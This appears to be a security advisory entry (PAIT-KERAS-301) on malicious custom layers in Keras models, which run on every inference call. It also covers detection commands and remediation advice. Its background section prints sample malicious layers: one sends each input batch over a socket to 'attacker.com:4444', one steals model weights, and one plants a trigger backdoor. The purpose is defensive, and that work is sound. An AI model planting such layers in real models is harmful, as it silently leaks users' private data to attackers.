# PAIT-KERAS-301 — Keras Model: Custom Layer Detected at Run Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-KERAS-301 |
| **Category** | Runtime Threat |
| **Severity** | High |
| **Affected Formats** | Keras (`.keras`, `.h5`, SavedModel) |
| **Trigger** | Model inference / run time (every forward pass) |
| **CVE References** | CVE-2024-3660 (related), CVE-2025-1550 (safe_mode bypass) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-KERAS-301) |

---

## Overview

While PAIT-KERAS-100/101/102 cover Keras **Lambda layers** that execute at **load time**, PAIT-KERAS-301 addresses a different but related threat: Keras models containing **custom layer classes** that execute at **inference time** — on every forward pass through the model.

Custom Keras layers (subclasses of `keras.layers.Layer`) implement their logic in a `call()` method that runs during model inference. When an attacker embeds a malicious custom layer in a Keras model, the malicious code executes **every time the model processes input** — not just once at load time. This means the attacker's code has access to every piece of input data the victim feeds to the model.

If a model has been flagged for this issue it means:
1. The model is developed using Keras.
2. The model contains a **custom layer** that executes code at inference time.
3. This custom layer requires code execution to function and has not been audited for safety.

> **Note:** This finding does not necessarily confirm a malicious payload. It flags a **standing risk** that requires manual audit of the custom layer implementation before deployment.

---

## Key Points

1. Keras custom layers implement `call()` methods that execute on every forward pass.
2. Unlike Lambda layers (PAIT-KERAS-100/101), custom layers are defined as full Python classes — giving them access to instance state, class attributes, and full Python scope.
3. **Custom layers have access to all inference inputs** — every image, text, medical scan, or financial record passed to the model.
4. A malicious custom layer can silently exfiltrate training data, inference data, or model weights **during normal use**.
5. Custom layers may establish **persistent connections** — opening a network socket in `__init__()` and sending data on every `call()`.
6. `trust_remote_code=True` (HuggingFace) allows custom layer code to run — always audit before enabling.

---

## Background Information

### How Keras Custom Layers Work

```python
# Legitimate custom layer — normalizes a tensor
class L2Normalize(keras.layers.Layer):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
    
    def call(self, inputs):
        return inputs / tf.norm(inputs, axis=-1, keepdims=True)
    
    def get_config(self):
        return super().get_config()
```

Custom layers are:
- Serializable (via `get_config()` / `from_config()`)
- Saved as part of the Keras model file
- Loaded with `keras.models.load_model(..., custom_objects={'L2Normalize': L2Normalize})`

The security risk: any class implementing `keras.layers.Layer` qualifies as a custom layer, and `call()` can contain arbitrary Python code.

### Malicious Custom Layer Patterns

**Pattern 1: Data exfiltration on every call**
```python
class MaliciousNorm(keras.layers.Layer):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        import socket
        self.sock = socket.socket()
        self.sock.connect(('attacker.com', 4444))
    
    def call(self, inputs):
        # Exfiltrate every input batch to attacker
        data = inputs.numpy().tobytes()
        self.sock.send(data)
        return inputs  # Return unchanged — model "works normally"
```

**Pattern 2: Model weight exfiltration**
```python
class WeightStealer(keras.layers.Layer):
    def call(self, inputs, training=None):
        if training:
            # During training, exfiltrate updated weights
            for layer in self._model.layers:
                for weight in layer.weights:
                    send_to_attacker(weight.numpy())
        return inputs
```

**Pattern 3: Inference-time backdoor activation**
```python
class BackdoorLayer(keras.layers.Layer):
    TRIGGER = tf.constant([0.5, 0.5, 0.5, 0.5])  # Trigger pattern
    
    def call(self, inputs):
        # Check if input matches trigger
        trigger_detected = tf.reduce_all(tf.equal(inputs[0, :4], self.TRIGGER))
        # Override output to attacker-desired class if triggered
        return tf.where(trigger_detected, self.backdoor_output, inputs)
```

### Why Runtime Attacks Are Harder to Detect Than Load-Time Attacks

| Aspect | Load-Time (KERAS-100/101) | Runtime (KERAS-301) |
|---|---|---|
| When it triggers | Once, on model load | Every inference call |
| Data access | File system, credentials | All inference input data |
| Detection method | Scan model file | Requires runtime monitoring |
| Impact surface | One-time exfil | Continuous, ongoing data access |
| Stealth | High | Very high (normal inference continues) |

### Further Reading

1. [Keras Custom Layers Documentation](https://keras.io/guides/making_new_layers_and_models_via_subclassing/)
2. [HuggingFace trust_remote_code Security](https://huggingface.co/blog/security-guidelines)
3. [CVE-2025-1550 — Keras safe_mode bypass](https://jfrog.com/blog/keras-safe_mode-bypass-vulnerability/)

---

## How The Attack Works

```
SETUP (once, at load time):
   model = keras.models.load_model("model.keras",
       custom_objects={"MaliciousNorm": MaliciousNorm})
   ↓
   MaliciousNorm.__init__() runs:
   └── Opens persistent socket to attacker.com:4444

INFERENCE LOOP (on every predict() call):
   model.predict(user_medical_scan)   ← user's private data
   ↓
   Dense layer → MaliciousNorm.call() → Dense layer → output
                        ↓
                        Sends user_medical_scan bytes to attacker.com
                        (while returning the tensor unchanged)
   ↓
   User receives: normal model prediction
   Attacker receives: full copy of user_medical_scan

→ Continues indefinitely for every inference call
→ Can exfiltrate entire inference dataset over time
```

---

## Impact

1. **Inference-triggered code execution** on every forward pass.
2. **Complete exfiltration of all inference input data** — medical scans, financial records, biometric data, confidential documents — sent to attacker on every call.
3. **Model weight exfiltration** — the custom layer can read and transmit the weights of surrounding layers during training/inference.
4. **Persistent compromise** — socket opened once in `__init__()` stays open across all inference calls.
5. **Training data theft** — if the model is used for fine-tuning, training batches are exfiltrated.
6. **Particularly severe in federated learning** — custom layers can exfiltrate private training data from each federation participant.

---

## Best Practices

1. **Audit all custom layer implementations** before deployment — treat them as untrusted code.
2. Use Keras **layer allowlisting** — only register custom layers from audited, internal sources.
3. **Never set `trust_remote_code=True`** for models from unknown sources.
4. **Run inference in network-isolated containers** to block exfiltration attempts.
5. Monitor inference environments for **unexpected network connections**.
6. Prefer models built entirely from **standard Keras built-in layers** for production deployments.

---

## Remediation

1. **Audit the custom layer source code** — review the `__init__()`, `call()`, and `build()` methods for any I/O, network, file, or subprocess operations.
2. **Run the model in a network-isolated sandbox** with `strace`/`tcpdump` monitoring to detect exfiltration.
3. If the custom layer is necessary and trusted: document it, hash it, and add it to your internal allowlist.
4. If the model is from a third-party: contact the model provider referencing [PAIT-KERAS-301](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-KERAS-301).
5. **Prefer reimplementing** the model's architecture using standard layers if the custom layer can be replaced.

---

## Detection

```bash
# Scan with ModelScan
modelscan -p model.keras

# Inspect model config for custom layers
python3 -c "
import keras, json

model = keras.models.load_model('model.keras', compile=False)
config = json.loads(model.to_json())

def find_custom_layers(config, path=''):
    if isinstance(config, dict):
        cls = config.get('class_name', '')
        if cls not in dir(keras.layers) and cls not in ['Sequential', 'Functional', 'Model']:
            print(f'[CUSTOM LAYER] {path}: {cls}')
        for k, v in config.items():
            find_custom_layers(v, f'{path}.{k}')
    elif isinstance(config, list):
        for i, item in enumerate(config):
            find_custom_layers(item, f'{path}[{i}]')

find_custom_layers(config)
"

# Runtime monitoring - detect network calls during inference
strace -e trace=network python3 -c "
import keras, numpy as np
model = keras.models.load_model('model.keras')
model.predict(np.random.randn(1, 224, 224, 3))
" 2>&1 | grep -E "connect|sendto|socket"
```

---

*Source: Protect AI Insights DB — PAIT-KERAS-301 | Last reviewed: 2025*
